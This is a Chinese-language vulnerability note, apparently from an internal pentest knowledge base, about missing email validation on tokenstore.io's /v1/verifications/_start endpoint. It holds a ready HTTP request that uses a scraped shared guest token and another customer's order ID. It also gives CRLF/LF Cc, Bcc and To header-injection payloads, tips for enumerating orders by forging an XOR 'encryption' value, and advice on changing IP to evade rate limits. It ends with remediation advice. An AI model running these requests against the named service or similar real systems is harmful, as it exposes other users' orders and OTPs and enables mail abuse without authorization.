# tokenstore.io POST /v1/verifications/_start：email 参数类型门与格式门双缺失

> 原始 vuln_class = input-validation；知识库分类枚举无此项，按影响面（邮件头注入→信息外带）归入 info-leak。

## 一、适用条件

- 目标为 tokenstore.io 系（BMA 自研 PHP 后端），端点 `POST /v1/verifications/_start`。
- **无需任何自有身份**：主站前端 bundle 内置共享访客 Bearer（`grep -oE '"Bearer [a-z0-9]{20,}"'`），
  实测即使不带 Authorization 亦可。
- 需要一个他人 `completed` 订单号（`orders_id`）——该接口不做订单归属校验。
- 需要 Origin: https://www.tokenstore.io（部分分支校验）。

## 二、基线请求

```http
POST /v1/verifications/_start HTTP/1.1
Host: api.tokenstore.io
Origin: https://www.tokenstore.io
Authorization: Bearer <主站前端共享访客 token>
Content-Type: application/json

{"type":"show_serials","email":"<任意邮箱>","orders_id":"<他人 completed 单号>"}
```

→ `200`，79B：`{"verification_key":"<uuid>","expire":<epoch>}`

## 三、五类畸形入参（全部 200 并正常签发 key）

| # | email 值 | 回显 | 说明 |
|---|---|---|---|
| 1 | `["<mailbox>"]`（JSON 数组） | `200 / 79B`，`verification_key` 正常签发 | **连类型门都没有** |
| 2 | `"<a>+zq1@gmail.com\r\nCc:<sink>"` | `200 / 79B` | CRLF + Cc 头注入串被原样接受 |
| 3 | `"<a>+zq2@gmail.com\nBcc:<sink>"` | `200 / 79B` | 裸 LF + Bcc 同样被接受 |
| 4 | `"<a>+zq3@gmail.com\r\nTo:<sink>"` | `200 / 79B` | CRLF + 覆盖收件人 |
| 5 | `"Acme <a+zq4@gmail.com>\r\nBcc:<sink>"` | `200 / 79B` | Name-\<addr\> 形态 + Bcc |
| 6 | 不含 `@` 的非邮箱串 | `200 / 79B` | 无任何格式校验 |

**决定性对照（同站、同位置）：** `/v1/web/promotions/_check_code` 的 `email` 传 JSON 数组
会直接 `500 TypeError` 并回显 `App.php:979`（见 kb#658）。
⇒ `_start` 连类型门都没有，是本端点特有的缺陷，不是平台通用行为。

## 四、下游落点（为什么这是"面"而不是纯噪声）

`email` 值在发信链路中被直接当作**信封发件人（From / Return-Path）**使用
（同任务另一条 finding 已证）。
本轮观察：畸形串确实进入了发信流程 —— 在可读落点邮箱侧看到 ≥8 封
`Mail Delivery Subsystem <mailer-daemon@googlemail.com>`、
`subject="Delivery Status Notification (Delay)"` 的 DSN，时间戳与各发 `_start` 时刻吻合。
⇒ 输入未被校验，且**发件人完全可控**。

## 五、影响边界（如实，定 low 的依据）

- **已确证**：`email` 参数的类型与格式校验完全缺失；该值 100% 进入发信流程并决定信封发件人。
- **未确证**：Bcc/Cc 实际投递未生效。
  - 落点池 A（mail.tm 自建信箱）：多轮 7s 轮询**零新邮件**；
  - 落点池 B（emailnator）：只有 Gmail 延迟型 DSN，无 `Order Detail OTP`、无 6 位 Code。
  - ⇒ 无法区分「邮件库剥离 CRLF」与「注入成功但目标不可达/被延迟」。
    因此**头注入本身未证实**，本条只确认输入校验缺失 + 信封发件人可控。

## 六、判据 / 证伪条件

- 判据：六类畸形入参全部 `200` 且回 `verification_key`；同站对照端点传数组则 `500`。
- 证伪 1：若 `_start` 对上述任一畸形入参返回 `400/406`，则"无校验"不成立。
- 证伪 2（升级条件）：若在**自控 SMTP 捕获端**（自建域 + 自控 MX）复测，
  Bcc/Cc 地址收到带 `Code:` 的 OTP 邮件 ⇒ 「头注入未生效」被推翻，
  应直接升级为 high/critical 的**取码闭环**。

## 七、复现要点与失败原因

1. `orders_id` 必须是 `completed` 单号；可由 `/v1/app/tron/scan` + 离线伪造 `encryption`
   枚举（该站 `encryption` 为固定密钥流 XOR，见 kb#716）。
2. 每单 `_end` 有配额（约 5 次/窗口），`_start` 也可能限速；换出口 IP 或放慢。
3. 必须带 `Origin: https://www.tokenstore.io`，否则部分分支 403。
4. 观测投递务必用**两个不同渠道**交叉：临时邮箱（mail.tm / emailnator）+ 自控 SMTP，
   只用其中一种容易把"库剥离 CRLF"误判成"注入未生效"。
5. 不要把 DSN 当作 OTP 到达的证据 —— Gmail 延迟 DSN 与本缺陷无关。

## 八、与既有条目的关系

- kb#670：`/v1/verifications/_end` 的 OTP 不消费 + 类型门分叉 + 429 阈值。端点不同。
- kb#658：`/v1/web/promotions/_check_code` 的 email 数组 → TypeError（本条的**对照组**）。
- kb#647：`/v1/verifications/basepay` 数组入参 → TypeError 泄露类名。端点不同。
- kb#715 / #716：`/v1/app/orders/_mesh_link_token` 缺归属校验 + 固定密钥流伪造。
- 本条新增：`_start` 的 **email 参数类型门 + 格式门双缺失**，以及它作为信封发件人的下游语义。

## 九、修复建议

对 `email` 施加：标量类型校验（拒绝数组/对象）+ RFC 5322 语法校验 + 拒绝任何 `\r`/`\n`；
信封发件人改用固定系统地址，把用户邮箱只放 `To`，并对 `To` 做转义。